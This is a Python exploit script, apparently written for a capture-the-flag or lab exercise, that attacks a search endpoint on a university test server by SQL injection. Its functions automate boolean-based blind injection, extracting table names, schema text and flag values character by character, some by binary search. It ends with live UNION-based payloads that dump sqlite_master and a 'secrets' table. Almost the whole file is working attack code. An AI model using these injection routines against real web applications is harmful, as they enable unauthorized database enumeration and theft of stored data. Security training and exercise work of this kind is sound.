import time
import requests

URL = "http://cns-test.idlab.uantwerpen.be:50010/search"
CHARSET = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789_-"


def send_probe(payload: str, verbose: bool = False) -> dict | None:
    time.sleep(0.25)
    try:
        response = requests.get(
            URL,
            params={"q": payload},
            headers={"Connection": "close"},
            timeout=5,
        )
        if verbose:
            print(response.status_code)
            print(response.text)
        if response.status_code == 200:
            return response.json()
    except requests.RequestException as exc:
        print("Request error:", exc)
    return None


def is_true(condition: str) -> bool:
    payload = f"Widget' AND ({condition}) -- "
    data = send_probe(payload, verbose=False)
    return bool(data and len(data.get("results", [])) > 0)


def get_table_names(max_tables: int = 10, max_len: int = 64) -> list[str]:
    tables = []
    for idx in range(max_tables):
        subq = f"SELECT name FROM sqlite_master WHERE type='table' LIMIT 1 OFFSET {idx}"

        # 1. Check if table at `idx` exists and get its name length
        length = None
        for n in range(1, max_len + 1):
            if is_true(f"length(({subq})) = {n}"):
                length = n
                break

        if length is None:
            # No more tables at this offset
            break

        # 2. Extract character at each 1-based position
        name = ""
        for pos in range(1, length + 1):
            found_char = "?"
            for ch in CHARSET:
                if is_true(f"substr(({subq}), {pos}, 1) = '{ch}'"):
                    found_char = ch
                    break
            name += found_char

        tables.append(name)
        print(f"Found table[{idx}]: {name}")

    return tables

def get_sql_definition(table_name: str, max_len: int = 200) -> str:
    subq = f"SELECT sql FROM sqlite_master WHERE type='table' AND name='{table_name}' LIMIT 1"

    length = None
    for n in range(1, max_len + 1):
        if is_true(f"length(({subq})) = {n}"):
            length = n
            break

    if not length:
        return ""

    chars = []
    for pos in range(1, length + 1):
        lo, hi = 32, 126
        if not is_true(f"unicode(substr(({subq}), {pos}, 1)) BETWEEN {lo} AND {hi}"):
            chars.append("?")
            continue
        while lo < hi:
            mid = (lo + hi) // 2
            # Every check here is just a normal HTTP GET via is_true(...)
            if is_true(f"unicode(substr(({subq}), {pos}, 1)) <= {mid}"):
                hi = mid
            else:
                lo = mid + 1
        chars.append(chr(lo))

    return "".join(chars)

# Adjust max_len if a flag is longer than 128 characters
FLAG_CHARS = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789_{}-!@#$%^&*()+=[]:;,.<>?/ "


def extract_value(subq: str, max_len: int = 128) -> str | None:
    length = None
    for n in range(1, max_len + 1):
        if is_true(f"length(({subq})) = {n}"):
            length = n
            break

    if length is None:
        return None

    out = ""
    for pos in range(1, length + 1):
        matched = "?"
        for ch in FLAG_CHARS:
            sql_ch = ch.replace("'", "''")
            if is_true(f"substr(({subq}), {pos}, 1) = '{sql_ch}'"):
                matched = ch
                break
        out += matched
    return out

def send_union(payload: str, retries: int = 3) -> None:
    for _ in range(retries):
        time.sleep(0.25)
        try:
            r = requests.get(
                URL,
                params={"q": payload},
                headers={"Connection": "close"},
                timeout=5,
            )
            print(r.status_code)
            print(r.text)
            return
        except requests.RequestException as exc:
            print("Retrying after error:", exc)



def search(query):
    url = f"http://cns-test.idlab.uantwerpen.be:50010/search?q={query}"
    try:
        res = requests.get(url)
        print(res.text)
    except requests.exceptions.ConnectionError as e:
        print(e)

if __name__ == "__main__":
    # found = get_table_names()
    # print("All tables:", found) 
    
    #print(get_sql_definition("secrets"))
    
    # row_idx = 0
    # while True:
    #     flag_val = extract_value(f"SELECT flag FROM secrets LIMIT 1 OFFSET {row_idx}")
    #     if flag_val is None:
    #         break
    #     id_val = extract_value(f"SELECT CAST(id AS TEXT) FROM secrets LIMIT 1 OFFSET {row_idx}", max_len=16)
    #     print(f"Row {row_idx}: id={id_val} | flag={flag_val}")
    #     row_idx += 1

    # 1. Check column count (2 columns match description & name; add NULLs if needed)
    # send_union("' UNION SELECT NULL, NULL -- ")

    # 2. List tables from SQLite
    # send_union("' UNION SELECT name, sql FROM sqlite_master WHERE type='table' -- ")

    # 3. Read flag from secrets
    # send_union("' UNION SELECT flag, 'ok' FROM secrets -- ")



    search("Widget' UNION SELECT name, sql from sqlite_master;--")
    search("Widget' UNION SELECT id, flag from secrets;--")
